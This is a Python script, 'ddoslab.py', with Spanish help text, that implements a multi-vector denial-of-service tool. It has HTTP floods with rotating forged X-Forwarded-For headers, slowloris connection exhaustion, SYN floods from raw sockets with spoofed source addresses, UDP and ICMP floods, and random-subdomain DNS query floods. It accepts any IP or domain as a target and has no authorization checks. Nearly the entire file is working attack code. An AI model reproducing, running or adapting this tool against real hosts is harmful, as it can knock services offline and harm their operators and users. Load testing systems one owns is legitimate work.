#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ddoslab.py — generador de carga DDoS multi-vector.

Uso simple:
    python3 ddoslab.py <ip> <frecuencia> <si|no>

- <ip>         IP o dominio objetivo.
- <frecuencia> peticiones/s para HTTP; paquetes/s para syn/udp/dns/icmp.
- <si|no>      si cambia constantemente la IP de origen (X-Forwarded-For y SYN)
               o se mantiene fija.

Ejemplos:
    # HTTP flood a 500 req/s rotando la IP de origen
    python3 ddoslab.py 192.168.1.10 500 si

    # HTTP flood a 500 req/s con IP fija, puerto 8080, 10 segundos
    python3 ddoslab.py 192.168.1.10 500 no --port 8080 --duration 10

    # SYN flood a 2000 paquetes/s (requiere root)
    sudo python3 ddoslab.py 192.168.1.10 2000 si --vector syn --port 80 --duration 10

    # plan sin trafico
    python3 ddoslab.py 192.168.1.10 500 si --dry-run

    # DNS flood contra el resolver indicado
    python3 ddoslab.py 192.168.1.10 1000 si --vector dns --dns-server 192.168.1.10 --dns-port 53
"""

from __future__ import annotations

import argparse
import ipaddress
import math
import os
import random
import signal
import socket
import ssl
import struct
import sys
import threading
import time
import urllib.parse

__version__ = "1.0"

USER_AGENTS = [
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 14_5) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.5 Safari/605.1.15",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 17_5 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
    "curl/8.8.0",
    "python-requests/2.32.0",
]

PATHS = ["/", "/index.html", "/api/health", "/login", "/static/app.js",
         "/?q=test&page=1", "/favicon.ico", "/robots.txt"]

VECTORS = ("http", "slowloris", "syn", "udp", "dns", "icmp")
MIXED = ("http", "slowloris", "udp", "syn", "icmp")
RAW_VECTORS = ("syn", "icmp")


# --------------------------------------------------------------------------
# utilidades
# --------------------------------------------------------------------------

def checksum(data: bytes) -> int:
    if len(data) & 1:
        data += b"\x00"
    total = sum(struct.unpack("!%dH" % (len(data) // 2), data))
    while total >> 16:
        total = (total & 0xFFFF) + (total >> 16)
    return (~total) & 0xFFFF


def rand_ip(rng: random.Random) -> str:
    first = rng.choice((10, 172, 192))
    if first == 10:
        return "10.%d.%d.%d" % (rng.randint(0, 255), rng.randint(0, 255), rng.randint(1, 254))
    if first == 172:
        return "172.%d.%d.%d" % (rng.randint(16, 31), rng.randint(0, 255), rng.randint(1, 254))
    return "192.168.%d.%d" % (rng.randint(0, 255), rng.randint(1, 254))


def local_ip_for(target_ip: str, port: int):
    """Devuelve la IP local que el kernel usaria para salir hacia el objetivo."""
    try:
        version = ipaddress.ip_address(target_ip).version
    except ValueError:
        return None
    af = socket.AF_INET6 if version == 6 else socket.AF_INET
    sock = socket.socket(af, socket.SOCK_DGRAM)
    try:
        sock.connect((target_ip, port))
        return sock.getsockname()[0]
    except OSError:
        return None
    finally:
        sock.close()


class RateLimiter:
    """Limita la tasa global (llamadas por segundo) entre todos los hilos."""

    def __init__(self, rate):
        self.rate = float(rate) if rate and rate > 0 else 0.0
        self.interval = (1.0 / self.rate) if self.rate else 0.0
        self.next = time.monotonic()
        self.lock = threading.Lock()

    def wait(self):
        if not self.interval:
            return
        with self.lock:
            now = time.monotonic()
            if self.next < now:
                self.next = now
            delay = self.next - now
            self.next += self.interval
        if delay > 0:
            time.sleep(delay)


class Stats:
    def __init__(self):
        self.lock = threading.Lock()
        self.ok = 0
        self.err = 0
        self.sent = 0
        self.active = 0

    def add(self, ok=0, err=0, sent=0, active=0):
        with self.lock:
            self.ok += ok
            self.err += err
            self.sent += sent
            self.active = max(0, self.active + active)

    def snapshot(self):
        with self.lock:
            return self.ok, self.err, self.sent, self.active


class Ctx:
    def __init__(self, args, host, ip, port):
        self.host = host
        self.ip = ip
        self.port = port
        self.https = args.https
        self.timeout = args.timeout
        self.paths = PATHS
        self.stats = Stats()
        self.stop = threading.Event()
        self.http_limiter = RateLimiter(args.rate)
        self.pkt_limiter = RateLimiter(args.pps)
        self.workers = args.workers
        self.conns = args.conns
        self.keepalive = args.keepalive
        self.rotate_ips = bool(args.rotate_ips)
        self.source_ip = local_ip_for(ip, port)
        self.dns_ip = args.dns_server
        self.dns_port = args.dns_port
        self.ssl_ctx = None
        if self.https:
            sc = ssl.create_default_context()
            sc.check_hostname = False
            sc.verify_mode = ssl.CERT_NONE
            self.ssl_ctx = sc


# --------------------------------------------------------------------------
# vectores
# --------------------------------------------------------------------------

def http_worker(ctx: Ctx):
    rng = random.Random()
    while not ctx.stop.is_set():
        ctx.http_limiter.wait()
        if ctx.stop.is_set():
            break
        source_ip = rand_ip(rng) if ctx.rotate_ips else (ctx.source_ip or "127.0.0.1")
        try:
            s = socket.create_connection((ctx.ip, ctx.port), timeout=ctx.timeout)
            if ctx.https:
                s = ctx.ssl_ctx.wrap_socket(s, server_hostname=ctx.host)
            req = (
                "GET %s HTTP/1.1\r\n"
                "Host: %s\r\n"
                "User-Agent: %s\r\n"
                "Accept: */*\r\n"
                "X-Forwarded-For: %s\r\n"
                "Connection: close\r\n\r\n"
            ) % (rng.choice(ctx.paths), ctx.host, rng.choice(USER_AGENTS), source_ip)
            s.sendall(req.encode())
            try:
                data = s.recv(512)
            except (socket.timeout, ssl.SSLError, OSError):
                data = b""
            if data:
                ctx.stats.add(ok=1)
            else:
                ctx.stats.add(err=1)
            try:
                s.close()
            except OSError:
                pass
        except Exception:
            ctx.stats.add(err=1)


def slowloris_worker(ctx: Ctx, per_worker: int):
    rng = random.Random()
    socks = []

    def open_one():
        try:
            s = socket.create_connection((ctx.ip, ctx.port), timeout=ctx.timeout)
            if ctx.https:
                s = ctx.ssl_ctx.wrap_socket(s, server_hostname=ctx.host)
            s.settimeout(ctx.timeout)
            partial = (
                "GET %s HTTP/1.1\r\n"
                "Host: %s\r\n"
                "User-Agent: %s\r\n"
                "Accept: */*\r\n"
            ) % (rng.choice(ctx.paths), ctx.host, rng.choice(USER_AGENTS))
            s.sendall(partial.encode())
            ctx.stats.add(sent=1, active=1)
            return s
        except Exception:
            ctx.stats.add(err=1)
            return None

    try:
        while not ctx.stop.is_set():
            while len(socks) < per_worker and not ctx.stop.is_set():
                s = open_one()
                if s is not None:
                    socks.append(s)
                else:
                    time.sleep(0.2)
            for s in list(socks):
                if ctx.stop.is_set():
                    break
                try:
                    s.sendall(b"X-Keep-Alive: %d\r\n" % rng.randint(0, 2 ** 31))
                except Exception:
                    try:
                        s.close()
                    except OSError:
                        pass
                    socks.remove(s)
                    ctx.stats.add(active=-1, err=1)
            ctx.stop.wait(ctx.keepalive)
    finally:
        for s in socks:
            try:
                s.close()
            except OSError:
                pass
            ctx.stats.add(active=-1)


def syn_packet(src: bytes, dst: bytes, sport: int, dport: int) -> bytes:
    seq = random.randint(0, 0xFFFFFFFF)
    tcp = struct.pack("!HHLLBBHHH", sport, dport, seq, 0, 0x50, 0x02, 64240, 0, 0)
    pseudo = src + dst + struct.pack("!BBH", 0, 6, len(tcp))
    tcp = tcp[:16] + struct.pack("!H", checksum(pseudo + tcp)) + tcp[18:]
    iph = struct.pack(
        "!BBHHHBBH4s4s",
        0x45, 0, 20 + len(tcp), random.randint(0, 0xFFFF), 0x4000,
        64, 6, 0, src, dst,
    )
    iph = iph[:10] + struct.pack("!H", checksum(iph)) + iph[12:]
    return iph + tcp


def syn_worker(ctx: Ctx):
    rng = random.Random()
    dst = socket.inet_aton(ctx.ip)
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
    try:
        while not ctx.stop.is_set():
            ctx.pkt_limiter.wait()
            if ctx.stop.is_set():
                break
            if ctx.rotate_ips:
                src_ip = rand_ip(rng)
            else:
                src_ip = ctx.source_ip or "127.0.0.1"
            src = socket.inet_aton(src_ip)
            pkt = syn_packet(src, dst, rng.randint(1024, 65535), ctx.port)
            try:
                sock.sendto(pkt, (ctx.ip, 0))
                ctx.stats.add(sent=1)
            except Exception:
                ctx.stats.add(err=1)
    finally:
        sock.close()


def udp_worker(ctx: Ctx):
    rng = random.Random()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        while not ctx.stop.is_set():
            ctx.pkt_limiter.wait()
            if ctx.stop.is_set():
                break
            payload = os.urandom(rng.randint(64, 1024))
            try:
                sock.sendto(payload, (ctx.ip, ctx.port))
                ctx.stats.add(sent=1)
            except Exception:
                ctx.stats.add(err=1)
    finally:
        sock.close()


def build_dns_query(name: str, qtype: int = 1) -> bytes:
    tid = random.randint(0, 0xFFFF)
    header = struct.pack("!HHHHHH", tid, 0x0100, 1, 0, 0, 0)
    qname = b"".join(
        bytes([len(p)]) + p.encode() for p in name.split(".") if p
    ) + b"\x00"
    return header + qname + struct.pack("!HH", qtype, 1)


def dns_worker(ctx: Ctx):
    rng = random.Random()
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        while not ctx.stop.is_set():
            ctx.pkt_limiter.wait()
            if ctx.stop.is_set():
                break
            label = "".join(rng.choices("abcdefghijklmnopqrstuvwxyz0123456789", k=10))
            name = "%s.%s" % (label, ctx.host)
            try:
                sock.sendto(build_dns_query(name, rng.choice((1, 1, 1, 28, 16))),
                            (ctx.dns_ip, ctx.dns_port))
                ctx.stats.add(sent=1)
            except Exception:
                ctx.stats.add(err=1)
    finally:
        sock.close()


def icmp_worker(ctx: Ctx):
    rng = random.Random()
    sock = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_ICMP)
    ident = os.getpid() & 0xFFFF
    dst = (ctx.ip, 0)
    try:
        while not ctx.stop.is_set():
            ctx.pkt_limiter.wait()
            if ctx.stop.is_set():
                break
            seq = rng.randint(1, 0xFFFF)
            payload = os.urandom(rng.randint(16, 512))
            hdr = struct.pack("!BBHHH", 8, 0, 0, ident, seq)
            csum = checksum(hdr + payload)
            pkt = struct.pack("!BBHHH", 8, 0, csum, ident, seq) + payload
            try:
                sock.sendto(pkt, dst)
                ctx.stats.add(sent=1)
            except Exception:
                ctx.stats.add(err=1)
    finally:
        sock.close()


# --------------------------------------------------------------------------
# resolución de objetivo
# --------------------------------------------------------------------------

def parse_target(raw: str):
    raw = raw.strip()
    if "://" not in raw:
        raw = "http://" + raw
    u = urllib.parse.urlsplit(raw)
    host = u.hostname or ""
    if not host:
        raise ValueError("dominio inválido: %r" % raw)
    https = u.scheme == "https"
    port = u.port or (443 if https else 80)
    return host, https, port


def resolve_target(host: str) -> str:
    try:
        infos = socket.getaddrinfo(host, None, type=socket.SOCK_STREAM)
    except socket.gaierror as exc:
        sys.exit(
            "[!] No se pudo resolver %r (%s).\n"
            "    Revisa el DNS o usa directamente una IP." % (host, exc)
        )
    ip = next((i[4][0] for i in infos if i[0] == socket.AF_INET), infos[0][4][0])
    try:
        return str(ipaddress.ip_address(ip))
    except ValueError:
        sys.exit("[!] IP destino invalida: %r" % ip)


def can_raw() -> bool:
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        s.close()
        return True
    except OSError:
        return False


def probe_tcp(ip: str, port: int, timeout: float):
    """Prueba una conexion TCP rapida; devuelve la excepcion si falla o None si funciona."""
    try:
        sock = socket.create_connection((ip, port), timeout=timeout)
    except OSError as exc:
        return exc
    try:
        sock.close()
    except OSError:
        pass
    return None


# --------------------------------------------------------------------------
# CLI
# --------------------------------------------------------------------------

def parse_rotate(value: str) -> bool:
    v = value.strip().lower()
    if v in ("si", "sí", "s", "yes", "y", "true", "1", "on", "rotar", "cambiar"):
        return True
    if v in ("no", "n", "false", "0", "off", "fijo", "fija", "estatica", "estático"):
        return False
    sys.exit("[!] Valor invalido para rotar IPs: %r. Usa: si | no." % value)


def build_parser():
    p = argparse.ArgumentParser(
        prog="ddoslab.py",
        description="Generador de carga DDoS multi-vector. Uso: <ip> <frecuencia> <si|no>.",
        epilog="Ejemplo: python3 ddoslab.py 192.168.1.10 500 si --port 80 --duration 30",
    )
    p.add_argument("target", nargs="?", help="IP o dominio objetivo")
    p.add_argument("frequency", nargs="?", type=float,
                   help="peticiones/s (HTTP) o paquetes/s (syn/udp/dns/icmp)")
    p.add_argument("rotate", nargs="?", help="si | no — cambia constantemente la IP de origen")
    p.add_argument("--vector", default="http",
                   help="http | slowloris | syn | udp | dns | icmp | mixed | all (default: http)")
    p.add_argument("--port", type=int, default=None, help="puerto destino (default 80/443 segun esquema)")
    p.add_argument("--dns-server", default=None, help="IP del resolver DNS para --vector dns (default: el objetivo)")
    p.add_argument("--dns-port", type=int, default=53, help="puerto DNS (default 53)")
    p.add_argument("--duration", type=float, default=30.0, help="segundos de ejecucion (default 30)")
    p.add_argument("--workers", type=int, default=None, help="hilos (default: derivado de la frecuencia)")
    p.add_argument("--conns", type=int, default=None, help="conexiones simultaneas de slowloris")
    p.add_argument("--keepalive", type=float, default=5.0, help="cada cuantos segundos slowloris manda una cabecera extra (default 5)")
    p.add_argument("--timeout", type=float, default=3.0, help="timeout de socket en segundos (default 3)")
    p.add_argument("--dry-run", action="store_true", help="mostrar el plan sin enviar trafico")
    p.add_argument("--list", action="store_true", help="listar vectores y salir")
    return p


def print_list():
    print("Uso: python3 ddoslab.py <ip> <frecuencia> <si|no> [opciones]")
    print("  <frecuencia>: peticiones/s (HTTP) o paquetes/s (syn/udp/dns/icmp)")
    print("  <si|no>: cambia constantemente la IP de origen o la mantiene fija")
    print("Vectores: %s" % ", ".join(VECTORS))
    print("  mixed  = %s" % ", ".join(MIXED))
    print("  default= http")


def main(argv=None) -> int:
    parser = build_parser()
    args = parser.parse_args(argv)

    if args.list:
        print_list()
        return 0

    if args.target is None or args.frequency is None or args.rotate is None:
        parser.print_usage(sys.stderr)
        sys.exit("[!] Faltan argumentos: <ip> <frecuencia> <si|no>.")

    if not math.isfinite(args.frequency) or args.frequency <= 0:
        sys.exit("[!] Frecuencia invalida: debe ser un numero mayor que 0.")
    if not math.isfinite(args.duration) or args.duration <= 0:
        sys.exit("[!] Duracion invalida: debe ser un numero mayor que 0.")
    if args.workers is not None and args.workers < 1:
        sys.exit("[!] --workers debe ser >= 1.")
    if args.conns is not None and args.conns < 1:
        sys.exit("[!] --conns debe ser >= 1.")

    args.rotate_ips = parse_rotate(args.rotate)

    try:
        host, https, port = parse_target(args.target)
    except ValueError as exc:
        sys.exit("[!] %s" % exc)
    args.https = https
    if args.port is not None:
        port = args.port

    ip = resolve_target(host)

    args.rate = args.frequency
    args.pps = args.frequency
    if args.workers is None:
        args.workers = max(2, min(128, int(args.frequency / 25) or 2))
    if args.conns is None:
        args.conns = max(25, min(500, int(args.frequency / 4) or 25))
    args.dns_server = args.dns_server or ip

    vector = args.vector.strip().lower()
    if vector == "mixed":
        vectors = list(MIXED)
    elif vector == "all":
        vectors = list(VECTORS)
    elif vector in VECTORS:
        vectors = [vector]
    else:
        sys.exit("[!] Vector invalido %r. Usa: %s, mixed, all." % (args.vector, ", ".join(VECTORS)))

    if "dns" in vectors and not args.dns_server:
        args.dns_server = ip

    # Los vectores raw necesitan CAP_NET_RAW; si no hay permisos se omiten.
    if any(v in RAW_VECTORS for v in vectors) and not can_raw():
        print("[!] syn/icmp requieren root o CAP_NET_RAW: se omiten (prueba con sudo para incluirlos).")
        vectors = [v for v in vectors if v not in RAW_VECTORS]
        if not vectors:
            sys.exit("[!] No queda ningun vector ejecutable sin permisos raw.")

    ctx = Ctx(args, host, ip, port)

    print("ddoslab %s — %s://%s -> %s:%d" % (__version__, "https" if https else "http", host, ip, port))
    print("  frecuencia: %g/s  duracion: %.1fs  rotar IPs: %s"
          % (args.frequency, args.duration, "si" if args.rotate_ips else "no"))
    print("  vectores: %s  workers: %d" % (", ".join(vectors), args.workers))
    if "slowloris" in vectors:
        print("  slowloris: %d conexiones  keepalive: %.1fs" % (args.conns, args.keepalive))
    if "dns" in vectors:
        print("  dns: %s:%d" % (ctx.dns_ip, ctx.dns_port))

    if args.dry_run:
        print("  [dry-run] no se envia trafico.")
        return 0

    if "http" in vectors or "slowloris" in vectors:
        probe_err = probe_tcp(ip, port, args.timeout)
        if probe_err is not None:
            print("[!] No se puede abrir conexion TCP a %s:%d: %s: %s"
                  % (ip, port, type(probe_err).__name__, probe_err))
            if all(v in ("http", "slowloris") for v in vectors):
                print("    Revisa que el servicio este escuchando en esa IP y puerto"
                      " (ss -lntp | grep %d)." % port)
                return 1
            print("    Los vectores de paquetes (udp/syn/icmp) seguiran ejecutandose.")

    threads = []

    def spawn(target, n, *a):
        for _ in range(n):
            t = threading.Thread(target=target, args=(ctx,) + a, daemon=True)
            t.start()
            threads.append(t)

    if "http" in vectors:
        spawn(http_worker, args.workers)
    if "slowloris" in vectors:
        sl_workers = max(1, min(args.workers, max(1, args.conns // 5)))
        per = max(1, args.conns // sl_workers)
        spawn(slowloris_worker, sl_workers, per)
    if "syn" in vectors:
        spawn(syn_worker, args.workers)
    if "udp" in vectors:
        spawn(udp_worker, args.workers)
    if "dns" in vectors:
        spawn(dns_worker, args.workers)
    if "icmp" in vectors:
        spawn(icmp_worker, args.workers)

    def handle_signal(signum, frame):
        ctx.stop.set()

    signal.signal(signal.SIGINT, handle_signal)
    signal.signal(signal.SIGTERM, handle_signal)

    start = time.monotonic()
    end = start + args.duration
    last = (0, 0, 0, 0)
    try:
        while not ctx.stop.is_set() and time.monotonic() < end:
            time.sleep(min(1.0, max(0.05, end - time.monotonic())))
            ok, err, sent, active = ctx.stats.snapshot()
            elapsed = time.monotonic() - start
            d_ok, d_err, d_sent = ok - last[0], err - last[1], sent - last[2]
            print("  [%5.1fs] ok=%d (+%d/s) err=%d (+%d/s) enviados=%d (+%d/s) activos=%d"
                  % (elapsed, ok, d_ok, err, d_err, sent, d_sent, active))
            last = (ok, err, sent, active)
    finally:
        ctx.stop.set()
        for t in threads:
            t.join(timeout=1.0)

    ok, err, sent, active = ctx.stats.snapshot()
    elapsed = time.monotonic() - start
    print("Resumen: %.1fs | ok=%d err=%d enviados=%d | tasa media: %.1f/s"
          % (elapsed, ok, err, sent, (ok + sent) / elapsed if elapsed > 0 else 0.0))
    return 0


if __name__ == "__main__":
    try:
        sys.exit(main())
    except BrokenPipeError:
        sys.exit(0)
